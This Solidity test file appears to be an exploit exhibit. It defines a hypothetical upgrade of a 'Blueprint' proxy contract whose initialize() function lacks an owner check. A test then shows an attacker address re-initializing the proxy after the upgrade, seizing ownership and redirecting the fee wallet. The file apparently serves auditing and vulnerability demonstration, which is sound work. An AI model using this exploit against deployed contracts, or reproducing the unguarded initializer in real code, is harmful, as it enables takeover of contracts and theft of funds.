// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/Blueprint.sol";
import "@openzeppelin/contracts-upgradeable/proxy/utils/Initializable.sol";
import "@openzeppelin/contracts-upgradeable/proxy/utils/UUPSUpgradeable.sol";
import "@openzeppelin/contracts-upgradeable/access/OwnableUpgradeable.sol";
import "@openzeppelin/contracts-upgradeable/utils/cryptography/EIP712Upgradeable.sol";

// Hypothetical next version following the same (flawed) pattern as BlueprintV5:
// initialize() bumps the reinitializer version but has no onlyOwner guard.
contract BlueprintV6_199_L11b3_r4 is Initializable, UUPSUpgradeable, OwnableUpgradeable, Blueprint {
    function initialize() public reinitializer(6) {
        __Ownable_init(msg.sender);
        VERSION = "6.0.0";
        __EIP712_init(SIGNING_DOMAIN, VERSION);
        __UUPSUpgradeable_init();
    }

    function _authorizeUpgrade(address newImplementation) internal override onlyOwner {}
}

contract Exploit_199_L11b3_r4 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // admin performs the V5 -> V6 upgrade

        // Admin (this contract, the owner) upgrades the proxy to the V6 implementation.
        BlueprintV6_199_L11b3_r4 newImpl = new BlueprintV6_199_L11b3_r4();
        blueprint.upgradeTo(address(newImpl));

        // Unprivileged attacker calls initialize() on the upgraded proxy.
        // It lacks onlyOwner, so whoever calls it first claims ownership.
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize failed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");

        // Confirm ownership by performing an onlyOwner action.
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(address(0x1234));
        assertEq(blueprint.feeCollectionWalletAddress(), address(0x1234), "onlyOwner call failed");
    }
}
